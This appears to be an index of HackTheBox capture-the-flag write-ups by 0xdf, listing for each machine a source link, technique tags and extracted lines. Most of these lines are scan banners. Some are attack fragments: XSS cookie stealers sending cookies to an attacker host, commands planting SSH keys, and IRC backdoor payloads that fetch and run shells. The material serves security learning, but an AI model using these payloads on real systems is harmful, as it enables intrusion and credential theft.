  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-13 22:59 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-13 23:00 UTC`
  - `CVE-2024-5932-rce.py`
  - `Updated `CVE-2024-5932-rce.py``
  - `uv run CVE-2024-5932-rce.py`
  - `Usage: CVE-2024-5932-rce.py [OPTIONS]`
  - `<deployment>-<replicaset-hash>-<pod-hash>`

## Gobox
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/08/30/htb-gobox.html
- Techniques indexées : uhc, ubuntu, golang, ssti, feroxbuster, youtube, python, python-cmd
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-26 12:14 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-26 12:17 EDT`
  - `RCE as root in aws Container`
  - `does a nice job talking about how to start looking for SSTI in Go. The payload`
  - `, it will make the request to run the command and use a regex to pull the SSTI result from the returned page.`
  - `The hostname is a hint that this might be or at least represent an AWS EC2 container / host. The AWS command line tool,`
  - `found four open TCP ports, SSH (22), and three HTTP servers (80, 4566, and 8080):`
  - `scans/nmap-alltcp <IP>`

## Gofer
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/10/28/htb-gofer.html
- Techniques indexées : debian, samba, netexec, smbclient, smtp, ffuf, feroxbuster, subdomain
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-10-23 21:05 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-10-23 21:06 EDT`
  - `I’ll try taking that hash to HashCat for cracking, but it doesn’t crack.`
  - `finds four open TCP ports, SSH (22), HTTP (80), netbois (139), and SMB (445), as well as a filtered SMTP port (25):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.10 seconds`
  - `22/tcp open ssh OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)`

## GoodGames
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/23/htb-goodgames.html
- Techniques indexées : uni-ctf, vhosts, sqli, sqli-bypass, sqli-union, feroxbuster, burp, burp-repeater
  - `Given the webserver is Python, server-side template injection (SSTI) is a common flaw to look for. To check for SSTI, I’ll give the standard payload,`
  - `If I change the username in Burp Repeater to a union injection payload, I’ll guess at the number of fields until I find that four works. On submitting`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-20 18:36 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-20 18:40 UTC`
  - `, I can try a simple payload to see if I can get system execution via this SSTI:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.28 seconds`

## Grandpa
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/05/28/htb-grandpa.html
- Techniques indexées : windows-2003, iis, gobuster, webdav, davtest, searchsploit, msfvenom, cve-2017-7269
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-27 15:22 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-27 15:24 EDT`
  - `Microsoft IIS 6.0 - WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow | windows/remote/41738.py`
  - `to examine the exploit code. It creates a payload that is modeled after an HTTP request, and includes shellcode to launch`
  - `python iis6-webdav-exploit.py`
  - `/opt/Windows-Exploit-Suggester/windows-exploit-suggester.py`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Granny
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/06/htb-granny.html
- Techniques indexées : webdav, aspx, webshell, meterpreter, windows, ms14-058, local-exploit-suggester, pwk
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-06 15:21 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-06 15:22 EST`
  - `Upload Webshell`
  - `The first thing I’ll need to do is upload my webshell. Kali has a simple one at`
  - `Now I’ll upload that to target as a txt using curl and the http put method:`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.50 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## GreenHorn
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/12/07/htb-greenhorn.html
- Techniques indexées : ubuntu, pluck-cms, gitea, pluck-module, webshell, password-reuse, depixalate, pdf
  - `git:x:114:120:Git Version Control,,,:/home/git:/bin/bash`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-22 15:15 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-22 15:16 EDT`
  - `finds three open TP ports, SSH (22) and two HTTP (80, 3000) servers:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.89 seconds`
  - `22/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)`

## Guardian
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/28/htb-guardian.html
- Techniques indexées : ubuntu, subdomain, ffuf, feroxbuster, php, idor, gitea, source-code
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-22 18:28 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-22 18:29 UTC`
  - `git clone http://jamil.enockson%40guardian.htb:DHsNnk3V503@gitea.guardian.htb/Guardian/portal.guardian.htb.git`
  - `"> <img src=x onerror=fetch('http://<IP>/exfil?cookie='+document.cookie)>`
  - `netexec ssh guardian.htb`
  - `is only accessible by root, but it’s almost certainly the default containerd runtime used by Docker or Kubernetes. I haven’t seen any Docker on this box, but maybe it’s a leftover.`
  - `Wrote SSH key to /home/mark/.ssh/authorized_keys`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Hackback
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/07/06/htb-hackback.html
- Techniques indexées : wfuzz, jq, gophish, php, php-disable-functions, aspx, rot13, javascript
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-27 15:45 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-27 15:48 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-27 15:49 EST`
  - `Sets a bunch of strings. All of the strings are set directly, except z, h, and y, each of which take an index (which is used to get one of a’s blobs) and a 4 byte key.`
  - `# To upload a file type: UPLOAD local_path remote_path`
  - `ProxyChains-3.1 (http://proxychains.sf.net)`
  - `UPLOAD nc64.exe nc.exe`
  - `If I run strings on the binary, I’ll see right at the top the strings`

## HackNet
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/01/17/htb-hacknet.html
- Techniques indexées : debian, django, django-pickle, feroxbuster, ffuf, gpg, gunicorn, hashcat
  - `it breaks and gets outside the escaping. Given that this is a Python webserver, I should check for template injection. I’ll use the SSTI polyglot from`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-08 01:53 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-08 01:57 UTC`
  - `I’ll throw together a quick Python script to automate this SSTI:`
  - `<SSTI payload>`
  - `netexec ssh hacknet.htb`
  - `This will create a pickled payload that will write my SSH key to sandy’s home directory when deserialized.`
  - `python3 exploit.py`

## Haircut
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/09/10/htb-haircut.html
- Techniques indexées : php, upload, command-injection, parameter-injection, webshell, gobuster, curl, filter
  - `curl: try 'curl --help' or 'curl --manual' for more information`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-09-03 15:51 EDT`
  - `Depending on what level of filtering is going on (if any), that could be vulnerable to a command injection and/or parameter injection attacks.`
  - `Upload Webshell`
  - `also worked. All of the reverse shells I typically use contain other filtered characters. But I can use the command injection to upload a shell:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Hancliffe
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/03/05/htb-hancliffe.html
- Techniques indexées : hashpass, nuxeo, uri-parsing, feroxbuster, ssti, java, windows, unified-remote
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-26 22:21 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-26 22:22 EST`
  - `about CVE-2018-16341, which the author calls “Nuxeo Authentication Bypass Remote Code Execution”.`
  - `The page also suggests this payload for RCE:`
  - `and take a look. It’s a legacy Python script. I can get it up to modern Python by replacing all the`
  - `Usage: python unified_remote_rce.py <target-ip> <local-http-ip> <payload-name>`
  - `When it gets to “Downloading Payload”, there’s a request at my listening Python webserver:`
  - `, but it’s copying into a 50 byte buffer here. That’s 30 bytes of overflow.`

## Hathor
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/11/19/htb-hathor.html
- Techniques indexées : crackmapexec, aspx, mojoportal, default-creds, upload, webshell, burp, burp-repeater
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-08 19:14 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-08 19:24 UTC`
  - `Looking at the request in Burp Repeater, the upload is attempted, but the server rejects it:`
  - `Impacket smbclient.py`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 20.12 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Hawk
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/11/30/htb-hawk.html
- Techniques indexées : drupal, ftp, openssl, openssl-bruteforce, php, credentials, h2, oscp-plus-v1
  - `python openssl-bruteforce/brute.py /usr/share/wordlists/rockyou.txt openssl-bruteforce/ciphers.txt .drupal.txt.enc 2> /dev/null`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-15 14:55 EST`
  - `.drupal.txt.enc: openssl enc'd data with salted password, base64 encoded`
  - `What? Why a python shell? The user’s shell is set to python:`
  - `'wget -O /root/.ssh/authorized_keys http://<IP>:81/id_rsa.pub'`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Haystack
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/11/02/htb-haystack.html
- Techniques indexées : gobuster, steganography, elasticsearch, ssh, kibana, cve-2018-17246, javascript, lfi
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-30 09:07 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-30 09:14 EDT`
  - `to get longer strings), and a base64 encoded string jumped out:`
  - `shows two webservers (TCP 80 and 9200), as well as SSH (TCP 22):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 20.01 seconds`

## Haze
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/06/28/htb-haze.html
- Techniques indexées : windows, active-directory, netexec, splunk, splunk-enterprise, cve-2024-36991, directory-traversal, file-read
  - `In general, this is better supported than the Python collector. I’ll upload the resulting archive to my local Bloodhound Docker and mark paul.taylor as owned.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-23 16:44 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-23 16:45 UTC`
  - `The hash is not actually a hash, but rather data encrypted with the value in the`
  - `G-->B(<a href='#password-spray'>Password spray</a>);`
  - `I can also do a full Bloodhound collection. Regardless, I’ll still have to do a password spray next.`
  - `As an owner of the group, I’ll re-run Bloodhound. I wasn’t able to get Rusthound to work, so I’ll fall back to Python:`
  - `.ccache bloodhound-ce-python`

## Headless
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/07/20/htb-headless.html
- Techniques indexées : debian, flask, python, burp, burp-repeater, xss, feroxbuster, ffuf
  - `The simplest XSS payload would to steal the cookie from whoever is looking at the report. I’ll add a simple cookie stealer:`
  - `cookie is made up of two base64 encoded strings with a`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-11 13:26 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-11 13:28 EDT`
  - `tag to the page with a source URL on my server that includes the user’s cookie. For this to work the cookie has to not be configured as`
  - `Command Injection RCE`
  - `I can try modifying parts of the cookie. If I start with the unmodified user cookie, I get 401 UNAUTHORIZED for`
  - `Python 3.11.9 (main, Apr 6 2024, 17:59:24) [GCC 11.4.0] on linux`

## Heal
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/05/17/htb-heal.html
- Techniques indexées : ubuntu, ffuf, subdomain, wkhtmltopdf, exiftool, feroxbuster, ruby, ruby-on-rails
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-13 20:02 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-13 20:03 UTC`
  - `, which returns 401 unauthorized for incorrect credentials, and a 200 with a JWT token in a JSON body for correct credentials.`
  - `endpoint jumps right out as taking a filename and returning a file. I’ll send that request to Burp Repeater. I’ll notice that my auth token is included in the`
  - `hashcat ralph.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `netexec ssh heal.htb`

## Health
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/01/07/htb-health.html
- Techniques indexées : feroxbuster, laravel, redirect, hook, gogs, ssrf, python, flask
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-01-06 20:29 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-01-06 20:31 UTC`
  - `hashcat susanne.hash /usr/share/wordlists/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `finds two open TCP ports, SSH (22) and two HTTP (80), and a filtered port 3000:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.32 seconds`

## Heist
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/11/30/htb-heist.html
- Techniques indexées : cisco, john, cisco-type-7, smbclient, smbmap, crackmapexec, rpcclient, ipc
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-20 19:10 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-20 19:11 EDT`
  - `/opt/john/run/john`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 21.59 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Help
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/06/08/htb-help.html
- Techniques indexées : graphql, curl, crackstation, gobuster, helpdeskz, searchsploit, exploit-db, sqli
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-24 12:37 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-24 14:30 EST`
  - `sqlmap identified the following injection point(s) with a total of 433 HTTP(s) requests:`
  - `Upload Webshell`
  - `Helpdeskz v1.0.2 - Unauthenticated shell upload exploit`
  - `where I’ll find two http servers (80 and 3000) and ssh (22):`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`

## Helpline
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/08/17/htb-helpline.html
- Techniques indexées : manageengine, servicedesk, default-creds, excel, cve-2017-9362, xxe, responder, cve-2017-11511
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-09 22:44 GMT Daylight Time`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-09 22:50 GMT Daylight Time`
  - `CVE-2017-9362 - XXE`
  - `CVE-2017-11511 - LFI / Arbitrary File Download`
  - `\scans\nmap-alltcp`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 14.30 seconds`
  - `\scans\nmap-scripts`

## Holiday
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/09/11/htb-holiday.html
- Techniques indexées : nodejs, gobuster, dirsearch, burp, xss, filter, sqli, command-injection
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-04 03:12 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-04 03:14 EDT`
  - `Getting a shell as algernon will take three distinct exploits: SQL injection, cross site scripting (xss), and command injection.`
  - `window.location = "http://<IP>:81/?cookie=" + encodeURI(document.getElementsByName("cookie")[0].value)`
  - `shows two ports, ssh (22) and http served by Node.js (8000):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Horizontall
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/05/htb-horizontall.html
- Techniques indexées : feroxbuster, source-code, vhosts, strapi, cve-2019-18818, cve-2019-19609, command-injection, burp
  - `Some Googling for “strapi exploit” leads to a few things of interest. I first found CVE-2019-19609, which is an authenticated RCE exploit, nicely explained`
  - `'mkdir -p /root/.ssh; echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing" >> /root/.ssh/authorized_keys'`
  - `python3 /opt/laravel-exploits/laravel-ignition-rce.py http://127.0.0.1:8000 ssh.phar`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-03 20:54 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-03 20:56 EDT`
  - `has a Python exploit script. It also shows how to check the strapi version at`
  - `python3 cve-2019-18818.py randomjunk http://api-prod.horizontall.htb 0xdf0xdf`
  - `Now I’ll run the Python script, passing it the serialized payload:`

## Hospital
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/04/13/htb-hospital.html
- Techniques indexées : windows, ubuntu, netexec, roundcube, upload, feroxbuster, ffuf, burp
  - `git clone https://github.com/synacktiv/CVE-2023-35001.git`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-09 01:19 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-09 01:20 EDT`
  - `, and upload it through Burp Repeater:`
  - `. It’s likely either a Docker container or a virtual machine running on the Windows OS. There are no indications this is a Docker container, so I’ll lean VM.`
  - `A-->C(<a href='#cve-2023-35001'>CVE-2023-35001</a>);`
  - `The GameOver(lay) vulnerability, CVE-2023-2640 and CVE-2023-32629 came out in July 2023, after this, which suggests this may be vulnerable.`
  - `wget <IP>/exploit`

## IClean
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/08/03/htb-iclean.html
- Techniques indexées : ubuntu, flask, feroxbuster, burp, burp-repeater, xss, ssti, crackstation
  - `That cookie looks like a JWT or Flask cookie, and given that site is likely running Flask, that fits:`
  - `The cookie kind of looks like an MD5 hash, and in fact it is the hash of “admin”:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-12 18:01 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-12 18:02 EDT`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.91 seconds`

## Imagery
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/01/24/htb-imagery.html
- Techniques indexées : xss, flask, python, werkzeug, command-injection, directory-traversal, source-code, crackstation
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-18 11:26 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-18 11:27 UTC`
  - `I’ll update the command injection payload, changing it from`
  - `There is a bug in the script that I can exploit to get a shell. By default, SSH uses the shell configured in`
  - `finds two open TCP ports, SSH (22) and HTTP (8000):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`
  - `Read data files from: /usr/bin/../share/nmap`

## Inception
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/04/htb-inception.html
- Techniques indexées : dompdf, feroxbuster, squid, proxychains, wfuzz, container, lxd, php-filter
  - `I could probably live with my webshell, or upload a more functional one, but not wanting to pass up a chance to practice Python, I’ll develop a forward shell. I recently did a`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-25 20:33 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-25 20:34 UTC`
  - `proxychains ssh root@localhost`
  - `CVE-2014-2383 - LFI`
  - `/opt/hashcat-6.2.5/hashcat.bin webdav.passwd rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Upload Webshell`

## Infiltrator
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/06/14/htb-infiltrator.html
- Techniques indexées : windows, active-directory, feroxbuster, netexec, username-anarchy, kerbrute, as-rep-roast, hashcat
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-03 13:24 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-03 13:26 EDT`
  - `hashcat l.clark.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `bloodhound-python`
  - `proxychains curl localhost:14125`
  - `ProxyChains-3.1 (http://proxychains.sf.net)`
  - `proxychains curl localhost:14125/api/users`

## Inject
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/07/08/htb-inject.html
- Techniques indexées : ubuntu, file-read, directory-traversal, tomcat, feroxbuster, burp-repeater, burp, spring-cloud-function-spel-injection
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-13 17:19 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-13 17:20 EDT`
  - `I’ll encode the payload with Base64:`
  - `finds two open TCP ports, SSH (22) and HTTP (8080):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.99 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)`

## Instant
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/03/01/htb-instant.html
- Techniques indexées : apk, android, feroxbuster, appetize, android-emulation, jadx-gui, subdomain, jwt
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-21 14:10 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-21 14:11 EST`
  - `This includes a hardcoded token that looks like a JWT. Taking a quick look in`
  - `hashes[<a href="#api-db">Wallet Hashes</a>]-->hashcat(<a href="#format-hashes">hashcat</a>);`
  - `hashcat-->shirohige_pass[<a href="#hashcat">shirohige Password<a/>];`
  - `git clone https://github.com/ItsWatchMakerr/SolarPuttyCracker.git`
  - `from 2022 asking for it. It’s not actually a new hash technique, just that Werkzeug stores the rellevant data (rounds, salt, hash, etc) in a different format than`
  - `expects. At the bottom of the issue, a user going by tititototutu posts a Python script to convert the hash to`

## Intelligence
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/11/27/htb-intelligence.html
- Techniques indexées : windows, crackmapexec, smbmap, smbclient, smb, dns, dnsenum, ldapsearch
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-12 21:33 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-12 21:40 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-11 20:52 EDT`
  - `exiftool 2020-01-01-upload.pdf`
  - `exiftool 2020-12-15-upload.pdf`
  - `bloodhound-python`
  - `to try to capture a Net-NTLMv2 hash. Responder runs with`
  - `sudo responder -I tun0`

## Intense
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/11/14/htb-intense.html
- Techniques indexées : snmp, snmpwalk, sqli, injection, sqlite, python, burp, bruteforce
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-05 14:58 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-05 14:59 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-08 15:33 EDT`
  - `Without the password, maybe I can use the hash to generate a cookie as admin. When a user logs in, the POST request goes to`
  - `git clone https://github.com/iagox86/hash_extender.git`
  - `The message is no longer ascii. But that’s ok because when it’s in the cookie, it’s base64-encoded.`
  - `isn’t going to scale when I want to overwrite a 1024 byte buffer but can only do it 255 bytes per write. I started a Python script to interact with the binary:`
  - `Identify Buffer Overflow`

## Intentions
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/10/14/htb-intentions.html
- Techniques indexées : ubuntu, php, laravel, feroxbuster, image-magick, sqli, second-order, second-order-sqli
  - `Cookie parameter 'XSRF-TOKEN' appears to hold anti-CSRF token. Do you want sqlmap to automatically update it in further requests? [y/N] N`
  - `Cookie parameter 'token' appears to hold anti-CSRF token. Do you want sqlmap to automatically update it in further requests? [y/N] N`
  - `To get a working injection, I’ll try to “fix” the injection query to get it working again while still having my injection. A simple first guess is setting genres to something like`
  - `The easiest way to get authed in Firefox is log out, put Burp Proxy in Intercept mode, and login with steve’s email and hash. When Burp catches this request, I’ll change`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-14 13:37 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-14 13:38 EDT`
  - `SQL Injection [sqlmap]`
  - `sqlmap identified the following injection point(s) with a total of 85 HTTP(s) requests:`

## Interface
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/05/13/htb-interface.html
- Techniques indexées : ubuntu, next-js, feroxbuster, subdomain, api, ffuf, dompdf, php
  - `from Positive Security describing an RCE exploit in dompdf version 1.2.0, which matches what is on Interface. This vulnerability is assigned CVE-2022-28368.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-12 20:25 UTC`
  - `git clone https://github.com/positive-security/dompdf-rce`
  - `I’ll start a Python webserver serving these files (I don’t want a PHP webserver, as it will run my PHP in the font). In Burp Repeater, I’ll send a request with HTML that loads`
  - `Arithmetic Expression Injection or Quoted Expression Injection`
  - `The POC exploit payload in the post that gives execution is`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Intuition
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/09/14/htb-intuition.html
- Techniques indexées : ffuf, subdomain, flask-unsign, flask, python, feroxbuster, xss, xss-cookie
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-03 10:50 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-03 10:52 EDT`
  - `cookie. It kind of looks like a JWT, but putting it into something like`
  - `It’s actually a Flask cookie, which share the three base64-encoded sections joined by periods, but uses a different format:`
  - `The site is using a cookie to pass status messages. Use of Flask cookies suggests this site is written in Python’s Flask framework.`
  - `"fetch('http://<IP>/description?cookie='+document.cookie)"`
  - `I’ll take this cookie and go into the Firefox dev tools under Storage and find cookies for this site. I’ll replace what’s there with adam’s cookie:`
  - `Searching for “Python-urllib/3.11 exploit” returns a different CVE:`

## Investigation
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/04/22/htb-investigation.html
- Techniques indexées : php, exiftool, feroxbuster, cve-2022-23935, command-injection, youtube, perl, open-injection
  - `Googling for “exiftool 12.37”, the top result is about a command injection vulnerability in Exiftool before 12.38:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-18 07:03 EDT`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.05 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Irked
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/04/27/htb-irked.html
- Techniques indexées : searchsploit, exploit-db, hexchat, irc, python, steganography, steghide, ssh
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-18 06:59 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-18 07:00 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-18 07:01 EST`
  - `It looks like the exploit is to connect and then send “AB;” + the payload + “\n”.`
  - `AB; cd /tmp; wget http://packetstormsecurity.org/groups/synnergy/bindshell-unix -O bindshell; chmod +x bindshell; ./bindshell &`
  - `AB; cd /tmp; wget http://efnetbs.webs.com/bot.txt -O bot; chmod +x bot; ./bot &`
  - `AB; cd /tmp; wget http://efnetbs.webs.com/r.txt -O rshell; chmod +x rshell; ./rshell &`
  - `This was a simple enough exploit, and I wanted a python implementation, so I wrote one. I had particular fun using`

## Jab
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/06/29/htb-jab.html
- Techniques indexées : windows, jabber, xmpp, openfire, netexec, pidgin, xmpp-console, as-rep-roast
  - `In researching how to get execution from this admin panel, I’ll come across CVE-2023-32315, a path traversal vulnerability in Openfire that leads to RCE.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-23 12:03 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-23 12:08 EDT`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Python Bloodhound collector`
  - `bloodhound-python`
